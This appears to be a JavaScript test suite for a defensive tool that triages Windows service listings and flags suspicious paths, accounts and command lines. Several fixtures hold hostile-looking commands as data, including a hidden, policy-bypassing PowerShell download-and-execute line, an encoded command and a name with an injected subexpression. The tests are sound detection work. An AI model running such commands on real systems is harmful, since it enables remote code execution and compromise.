import assert from "node:assert/strict";
import test from "node:test";

import {
  reviewServiceOutput,
  SERVICE_REVIEW_MAX_CHARACTERS,
} from "../site/.vitepress/theme/tools/service-review.js";
import { serviceReviewStatus } from "../site/.vitepress/theme/tools/service-status.js";

function review(records) {
  return reviewServiceOutput(JSON.stringify(records));
}

function signalIds(record) {
  return new Set(record.signals.map((signal) => signal.id));
}

test("reviews PowerShell JSON without depending on property casing", () => {
  const result = review([
    {
      name: "Updater",
      state: "Running",
      startname: "LocalSystem",
      pathname: "C:\\Users\\Public\\updater.exe -service",
      startmode: "Auto",
    },
    {
      Name: "EventLog",
      State: "Running",
      StartName: "NT AUTHORITY\\LocalService",
      PathName: "C:\\Windows\\System32\\svchost.exe -k LocalServiceNetworkRestricted",
    },
  ]);

  assert.equal(result.format, "json");
  assert.equal(result.records[0].name, "Updater");
  assert.equal(result.records[0].priority, "priority");
  assert.ok(signalIds(result.records[0]).has("user-writable-location"));
  assert.equal(result.records[1].priority, "baseline");
});

test("parses ConvertTo-Csv output with commas and escaped quotes", () => {
  const result = reviewServiceOutput([
    '"Name","State","StartName","PathName"',
    '"OddSvc","Running","LocalSystem","\\\\server\\share\\service.exe --label ""north, east"""',
  ].join("\n"));

  assert.equal(result.format, "csv");
  assert.equal(result.records[0].pathName, '\\\\server\\share\\service.exe --label "north, east"');
  assert.ok(signalIds(result.records[0]).has("network-path"));
});

test("parses the aligned table after a prompt and keeps incomplete paths unclassified", () => {
  const result = reviewServiceOutput(`
PS C:\\Users\\tony> Get-CimInstance Win32_Service | Select-Object Name, State, StartName, PathName

Name              State   StartName                   PathName
----              -----   ---------                   --------
AppHostSvc        Running localSystem                 C:\\Windows\\system32\\svchost.exe -k apphost
CentralAdminAgent Stopped LocalSystem                 "C:\\Program Files (x86)\\fiScanner\\Scann...
LSM               Running
`);

  assert.equal(result.format, "table");
  assert.equal(result.records.length, 3);
  assert.ok(!result.records.some((record) => record.name === "Get-CimInstance"));

  const truncated = result.records.find((record) => record.name === "CentralAdminAgent");
  assert.equal(truncated.priority, "unclassified");
  assert.deepEqual([...signalIds(truncated)], ["truncated-path"]);

  const missing = result.records.find((record) => record.name === "LSM");
  assert.equal(missing.priority, "unclassified");
  assert.ok(signalIds(missing).has("missing-path"));
});

test("catalogues unusual service image locations and path forms", () => {
  const cases = [
    ["Profile", "C:\\Users\\tony\\AppData\\Roaming\\svc.exe", "user-writable-location"],
    ["Public", "C:\\Users\\Public\\svc.exe", "user-writable-location"],
    ["ProgramData", "C:\\ProgramData\\Vendor\\svc.exe", "programdata-location"],
    ["Temp", "C:\\Windows\\Temp\\svc.exe", "temporary-location"],
    ["Recycle", "C:\\$Recycle.Bin\\svc.exe", "persistence-prone-location"],
    ["Tasks", "C:\\Windows\\Tasks\\svc.exe", "persistence-prone-location"],
    ["Spool", "C:\\Windows\\System32\\spool\\drivers\\color\\svc.exe", "persistence-prone-location"],
    ["WebRoot", "C:\\inetpub\\wwwroot\\svc.exe", "persistence-prone-location"],
    ["Unc", "\\\\server\\share\\svc.exe", "network-path"],
    ["Device", "\\\\?\\C:\\ProgramData\\svc.exe", "device-path"],
    ["Relative", "bin\\svc.exe", "relative-path"],
    ["Environment", "%ProgramData%\\Vendor\\svc.exe", "environment-path"],
    ["Traversal", "C:\\Program Files\\Vendor\\..\\Temp\\svc.exe", "path-traversal"],
    ["Ads", "C:\\ProgramData\\Vendor\\host.txt:svc.exe", "alternate-data-stream"],
    ["Unicode", "C:\\ProgramData\\Vendor\\invoice\u202Efdp.exe", "unicode-control"],
    ["DoubleExtension", "C:\\ProgramData\\Vendor\\invoice.pdf.exe", "double-extension"],
    ["Document", "C:\\ProgramData\\Vendor\\payload.docx", "non-service-payload"],
    ["Masquerade", "C:\\ProgramData\\Vendor\\svch0st.exe", "masquerading-image"],
  ];

  const result = review(cases.map(([Name, PathName]) => ({
    Name,
    State: "Running",
    StartName: "LocalSystem",
    PathName,
  })));

  for (const [name, , expected] of cases) {
    const record = result.records.find((entry) => entry.name === name);
    assert.ok(signalIds(record).has(expected), `${name} should emit ${expected}`);
  }
});

test("catalogues shell and command-line execution behavior", () => {
  const result = review([
    {
      Name: "PowerShellPolicy",
      State: "Running",
      StartName: "LocalSystem",
      PathName: 'powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "iex (iwr http://10.0.0.1/a)"',
    },
    {
      Name: "CmdChain",
      State: "Running",
      StartName: "LocalSystem",
      PathName: "cmd.exe /c whoami > C:\\ProgramData\\result.txt && calc.exe",
    },
    {
      Name: "ScriptPayload",
      State: "Stopped",
      StartName: "LocalSystem",
      PathName: "C:\\ProgramData\\Vendor\\start.ps1",
    },
  ]);

  const powershell = signalIds(result.records.find((record) => record.name === "PowerShellPolicy"));
  for (const expected of [
    "script-host",
    "encoded-or-download-command",
    "hidden-window",
    "policy-bypass",
    "inline-command",
  ]) assert.ok(powershell.has(expected), `PowerShellPolicy should emit ${expected}`);

  const cmd = signalIds(result.records.find((record) => record.name === "CmdChain"));
  assert.ok(cmd.has("script-host"));
  assert.ok(cmd.has("inline-command"));
  assert.ok(cmd.has("command-chaining"));

  assert.ok(signalIds(result.records.find((record) => record.name === "ScriptPayload")).has("script-payload"));
});

test("treats a quoted Program Files vendor service as an investigation lead, not a writable path", () => {
  const result = review({
    Name: "VendorAgent",
    State: "Running",
    StartName: "LocalSystem",
    PathName: '"C:\\Program Files\\Vendor\\agent.exe" --service',
  });
  const record = result.records[0];

  assert.equal(record.priority, "investigate");
  assert.deepEqual([...signalIds(record)], ["privileged-nonbaseline-image"]);
});

test("flags a root-level LocalSystem vendor service for investigation without claiming writability", () => {
  const result = review({
    Name: "bd",
    State: "Running",
    StartName: "LocalSystem",
    PathName: "C:\\bd\\bd.exe",
  });
  const record = result.records[0];

  assert.ok(signalIds(record).has("privileged-nonbaseline-image"));
  assert.equal(record.priority, "investigate");
  assert.doesNotMatch(
    record.signals.map(({ label, detail }) => `${label} ${detail}`).join(" "),
    /writable|modifiable|exploitable/i,
  );
  assert.match(record.permissionCommand, /\$serviceName\s*=\s*'bd'/);
  assert.match(record.permissionCommand, /ConvertTo-Json -Depth 8/);
});

test("flags privileged vendor install locations without inferring path permissions", () => {
  const result = review([
    {
      Name: "RootVendor",
      State: "Running",
      StartName: "LocalSystem",
      PathName: "C:\\Vendor\\svc.exe",
    },
    {
      Name: "OtherDriveVendor",
      State: "Running",
      StartName: "LocalSystem",
      PathName: "D:\\Apps\\svc.exe",
    },
    {
      Name: "ProgramFilesVendor",
      State: "Running",
      StartName: "LocalSystem",
      PathName: '"C:\\Program Files\\Vendor\\svc.exe" --service',
    },
  ]);

  for (const record of result.records) {
    assert.ok(
      signalIds(record).has("privileged-nonbaseline-image"),
      `${record.name} should be reviewed as a privileged non-baseline image`,
    );
  }
});

test("does not promote unresolved or malformed privileged paths", () => {
  const result = review([
    { Name: "Relative", State: "Running", StartName: "LocalSystem", PathName: "bin\\svc.exe" },
    { Name: "Unc", State: "Running", StartName: "LocalSystem", PathName: "\\\\server\\share\\svc.exe" },
    { Name: "Environment", State: "Running", StartName: "LocalSystem", PathName: "%ProgramData%\\svc.exe" },
    { Name: "Truncated", State: "Running", StartName: "LocalSystem", PathName: "C:\\Vendor\\svc..." },
    { Name: "Malformed", State: "Running", StartName: "LocalSystem", PathName: '"C:\\Vendor\\svc.exe' },
  ]);

  for (const record of result.records) {
    assert.ok(
      !signalIds(record).has("privileged-nonbaseline-image"),
      `${record.name} should require complete local path evidence`,
    );
    assert.equal(record.permissionCommand, "");
  }
});

test("keeps canonical Windows services out of privileged vendor triage", () => {
  const result = review({
    Name: "EventLog",
    State: "Running",
    StartName: "NT AUTHORITY\\LocalService",
    PathName: "C:\\Windows\\System32\\svchost.exe -k LocalServiceNetworkRestricted",
  });

  assert.equal(result.records[0].priority, "baseline");
  assert.ok(!signalIds(result.records[0]).has("privileged-nonbaseline-image"));
  assert.equal(result.records[0].permissionCommand, "");
});

test("does not treat ordinary vendor URLs or config flags as shell behavior", () => {
  const result = review([
    {
      Name: "EndpointAgent",
      State: "Running",
      StartName: "LocalSystem",
      PathName: '"C:\\Program Files\\Vendor\\agent.exe" --endpoint https://example.com/api',
    },
    {
      Name: "ConfigAgent",
      State: "Running",
      StartName: "LocalSystem",
      PathName: '"C:\\Program Files\\Vendor\\agent.exe" -c config.yml',
    },
  ]);

  for (const record of result.records) {
    assert.equal(record.priority, "investigate");
    assert.deepEqual([...signalIds(record)], ["privileged-nonbaseline-image"]);
  }
});

test("does not treat vendor mentions of curl as download execution", () => {
  const result = review({
    Name: "TransportAgent",
    State: "Running",
    StartName: "LocalSystem",
    PathName: '"C:\\Program Files\\Vendor\\agent.exe" --transport curl --endpoint https://example.com',
  });

  assert.equal(result.records[0].priority, "investigate");
  assert.ok(!signalIds(result.records[0]).has("encoded-or-download-command"));
});

test("distinguishes interpreter code flags from script arguments", () => {
  const result = review([
    {
      Name: "PythonConfig",
      State: "Running",
      StartName: "NT AUTHORITY\\LocalService",
      PathName: '"C:\\Program Files\\Python\\python.exe" service.py -c config.yml',
    },
    {
      Name: "PythonInline",
      State: "Running",
      StartName: "NT AUTHORITY\\LocalService",
      PathName: '"C:\\Program Files\\Python\\python.exe" -u -c "print(1)"',
    },
  ]);

  assert.ok(!signalIds(result.records.find((record) => record.name === "PythonConfig")).has("inline-command"));
  assert.ok(signalIds(result.records.find((record) => record.name === "PythonInline")).has("inline-command"));
});

test("reports an unquoted privileged path without claiming exploitability", () => {
  const result = review({
    Name: "VendorAgent",
    State: "Running",
    StartName: "LocalSystem",
    PathName: "C:\\Program Files\\Vendor Agent\\agent.exe --service",
  });

  const signal = result.records[0].signals.find((entry) => entry.id === "unquoted-path");
  assert.ok(signal);
  assert.match(signal.detail, /does not establish exploitability/i);
});

test("does not run path rules against an ellipsized command", () => {
  const result = review({
    Name: "Unknown",
    State: "Running",
    StartName: "LocalSystem",
    PathName: "C:\\Users\\Public\\svc...",
  });

  assert.equal(result.records[0].priority, "unclassified");
  assert.deepEqual([...signalIds(result.records[0])], ["truncated-path"]);
});

test("keeps any unbalanced command quote unclassified", () => {
  const result = review({
    Name: "BrokenVendor",
    State: "Running",
    StartName: "LocalSystem",
    PathName: '"C:\\Program Files\\Vendor\\agent.exe" --name "open',
  });

  assert.equal(result.records[0].priority, "unclassified");
  assert.deepEqual([...signalIds(result.records[0])], ["unbalanced-quote"]);
});

test("recognizes an extensionless unquoted image path with spaces", () => {
  const result = review({
    Name: "ExtensionlessVendor",
    State: "Running",
    StartName: "LocalSystem",
    PathName: "C:\\Program Files\\Vendor\\agent --service",
  });

  assert.ok(signalIds(result.records[0]).has("unquoted-path"));
});

test("does not mistake an absolute positional argument for an extensionless image continuation", () => {
  const result = review({
    Name: "ExtensionlessVendor",
    State: "Running",
    StartName: "LocalSystem",
    PathName: "C:\\Vendor\\agent C:\\Vendor\\config",
  });

  assert.ok(!signalIds(result.records[0]).has("unquoted-path"));
});

test("prioritizes encoded shell commands and unexpected built-in images", () => {
  const result = review([
    {
      Name: "JobRunner",
      State: "Running",
      StartName: "LocalSystem",
      PathName: '"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -EncodedCommand SQBFAFgA',
    },
    {
      Name: "Spooler",
      State: "Running",
      StartName: "LocalSystem",
      PathName: "C:\\Windows\\System32\\notspooler.exe",
    },
  ]);

  assert.ok(result.records.every((record) => record.priority === "priority"));
  assert.ok(result.records.flatMap((record) => [...signalIds(record)]).includes("encoded-or-download-command"));
  assert.ok(result.records.flatMap((record) => [...signalIds(record)]).includes("unexpected-system-service-image"));
});

test("treats a stopped defense service as a baseline question, not a verdict", () => {
  const result = review({
    Name: "WinDefend",
    State: "Stopped",
    StartName: "LocalSystem",
    PathName: '"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe"',
  });

  const signal = result.records[0].signals.find((entry) => entry.id === "defense-service-stopped");
  assert.match(signal.detail, /another security product may explain/i);
});

test("distinguishes local, domain, managed, virtual, and interactive service identities", () => {
  const result = review([
    {
      Name: "LocalDesktopUser",
      State: "Running",
      StartName: ".\\tony",
      PathName: '"C:\\Program Files\\Vendor\\agent.exe"',
    },
    {
      Name: "DomainDesktopUser",
      State: "Running",
      StartName: "LAB\\alice",
      PathName: '"C:\\Program Files\\Vendor\\agent2.exe"',
    },
    {
      Name: "ManagedAccount",
      State: "Running",
      StartName: "LAB\\svc_app$",
      PathName: '"C:\\Program Files\\Vendor\\agent3.exe"',
    },
    {
      Name: "VirtualAccount",
      State: "Running",
      StartName: "NT SERVICE\\VendorAgent",
      PathName: '"C:\\Program Files\\Vendor\\agent4.exe"',
    },
  ]);

  const local = signalIds(result.records.find((record) => record.name === "LocalDesktopUser"));
  assert.ok(local.has("local-user-account"));
  assert.ok(local.has("interactive-user-account"));

  const domain = signalIds(result.records.find((record) => record.name === "DomainDesktopUser"));
  assert.ok(domain.has("domain-user-account"));
  assert.ok(domain.has("interactive-user-account"));

  assert.ok(signalIds(result.records.find((record) => record.name === "ManagedAccount")).has("managed-service-account"));
  assert.ok(signalIds(result.records.find((record) => record.name === "VirtualAccount")).has("virtual-service-account"));
});

test("flags a built-in service using an unexpected account", () => {
  const result = review({
    Name: "EventLog",
    State: "Running",
    StartName: ".\\tony",
    PathName: "C:\\Windows\\System32\\svchost.exe -k LocalServiceNetworkRestricted",
  });

  assert.ok(signalIds(result.records[0]).has("unexpected-system-service-account"));
  assert.equal(result.records[0].priority, "priority");
});

test("flags familiar Windows image names outside their canonical directories", () => {
  const result = review({
    Name: "UpdateHost",
    State: "Running",
    StartName: "LocalSystem",
    PathName: "C:\\ProgramData\\Vendor\\svchost.exe",
  });

  assert.ok(signalIds(result.records[0]).has("windows-image-outside-system-directory"));
  assert.equal(result.records[0].priority, "priority");
});

test("investigates an unknown service that launches svchost", () => {
  const result = review({
    Name: "UnknownHostGroup",
    State: "Running",
    StartName: "LocalSystem",
    PathName: "C:\\Windows\\System32\\svchost.exe -k UnknownHostGroup",
  });

  assert.equal(result.records[0].priority, "investigate");
});

test("defers canonical built-in checks for unresolved environment paths", () => {
  const result = review({
    Name: "EventLog",
    State: "Running",
    StartName: "NT AUTHORITY\\LocalService",
    PathName: "%SystemRoot%\\System32\\svchost.exe -k LocalServiceNetworkRestricted",
  });
  const ids = signalIds(result.records[0]);

  assert.ok(ids.has("environment-path"));
  assert.ok(!ids.has("unexpected-system-service-image"));
  assert.ok(!ids.has("windows-image-outside-system-directory"));
});

test("defers canonical built-in checks for dot path segments", () => {
  const result = review({
    Name: "EventLog",
    State: "Running",
    StartName: "NT AUTHORITY\\LocalService",
    PathName: "C:\\Windows\\System32\\.\\svchost.exe -k LocalServiceNetworkRestricted",
  });
  const ids = signalIds(result.records[0]);

  assert.ok(ids.has("path-traversal"));
  assert.ok(!ids.has("unexpected-system-service-image"));
  assert.ok(!ids.has("windows-image-outside-system-directory"));
});

test("keeps representative Windows images baseline-looking and VMware contextual", () => {
  const result = review([
    {
      Name: "EventLog",
      State: "Running",
      StartName: "NT AUTHORITY\\LocalService",
      PathName: "C:\\Windows\\System32\\svchost.exe -k LocalServiceNetworkRestricted",
    },
    {
      Name: "SamSs",
      State: "Running",
      StartName: "LocalSystem",
      PathName: "C:\\Windows\\System32\\lsass.exe",
    },
    {
      Name: "Spooler",
      State: "Running",
      StartName: "LocalSystem",
      PathName: "C:\\Windows\\System32\\spoolsv.exe",
    },
    {
      Name: "msiserver",
      State: "Stopped",
      StartName: "LocalSystem",
      PathName: "C:\\Windows\\System32\\msiexec.exe /V",
    },
    {
      Name: "VSS",
      State: "Stopped",
      StartName: "LocalSystem",
      PathName: "C:\\Windows\\System32\\vssvc.exe",
    },
    {
      Name: "VMTools",
      State: "Running",
      StartName: "LocalSystem",
      PathName: '"C:\\Program Files\\VMware\\VMware Tools\\vmtoolsd.exe"',
    },
  ]);

  for (const name of ["EventLog", "SamSs", "Spooler", "msiserver", "VSS"]) {
    assert.equal(result.records.find((record) => record.name === name).priority, "baseline", `${name} should be baseline-looking`);
  }
  const vmware = result.records.find((record) => record.name === "VMTools");
  assert.equal(vmware.priority, "investigate");
  assert.ok(signalIds(vmware).has("privileged-nonbaseline-image"));
});

test("preserves and annotates duplicate service names", () => {
  const result = review([
    {
      Name: "VendorAgent",
      State: "Running",
      StartName: "LocalSystem",
      PathName: '"C:\\Program Files\\Vendor\\agent.exe" --one',
    },
    {
      Name: "vendoragent",
      State: "Stopped",
      StartName: "LocalSystem",
      PathName: '"C:\\Program Files\\Vendor\\agent.exe" --two',
    },
  ]);

  assert.equal(result.records.length, 2);
  assert.ok(result.records.every((record) => signalIds(record).has("duplicate-service-name")));
  assert.ok(result.records.every((record) => record.priority === "priority"));
});

test("annotates exact duplicate third-party command lines but ignores shared Windows hosts", () => {
  const result = review([
    {
      Name: "VendorOne",
      State: "Running",
      StartName: "LocalSystem",
      PathName: '"C:\\Program Files\\Vendor\\agent.exe" --service',
    },
    {
      Name: "VendorTwo",
      State: "Running",
      StartName: "LocalSystem",
      PathName: '"C:\\Program Files\\Vendor\\agent.exe" --service',
    },
    {
      Name: "BITS",
      State: "Running",
      StartName: "NT AUTHORITY\\LocalService",
      PathName: "C:\\Windows\\System32\\svchost.exe -k netsvcs",
    },
    {
      Name: "wuauserv",
      State: "Running",
      StartName: "NT AUTHORITY\\LocalService",
      PathName: "C:\\Windows\\System32\\svchost.exe -k netsvcs",
    },
  ]);

  for (const name of ["VendorOne", "VendorTwo"]) {
    assert.ok(signalIds(result.records.find((record) => record.name === name)).has("duplicate-command-line"));
  }
  for (const name of ["BITS", "wuauserv"]) {
    assert.ok(!signalIds(result.records.find((record) => record.name === name)).has("duplicate-command-line"));
  }
});

test("renders service names in a PowerShell literal without interpolation", () => {
  const result = review({
    Name: "MSSQL$SQLEXPRESS$(Get-Process)'Lab",
    State: "Running",
    StartName: "LocalSystem",
    PathName: '"C:\\Program Files\\Vendor\\agent.exe"',
  });

  assert.equal(
    result.records[0].followUp,
    "Get-CimInstance Win32_Service -Filter 'Name=''MSSQL$SQLEXPRESS$(Get-Process)''''Lab''' | Format-List Name, State, StartName, PathName",
  );
  assert.ok(!result.records[0].followUp.includes('-Filter "'));
});

test("rejects malformed and oversized input", () => {
  assert.match(reviewServiceOutput("not a service table").error, /No supported service table/);
  assert.match(reviewServiceOutput("x".repeat(SERVICE_REVIEW_MAX_CHARACTERS + 1)).error, /exceeds/);
});

test("status copy is bounded and includes every bucket", () => {
  const status = serviceReviewStatus({
    records: [{}, {}],
    counts: { priority: 1, investigate: 0, context: 0, unclassified: 1, baseline: 0 },
  });
  assert.equal(status, "Review complete. 2 records: 1 priority, 0 investigate, 0 context, 1 unclassified, 0 baseline-looking.");
  assert.ok(status.length < 140);
});
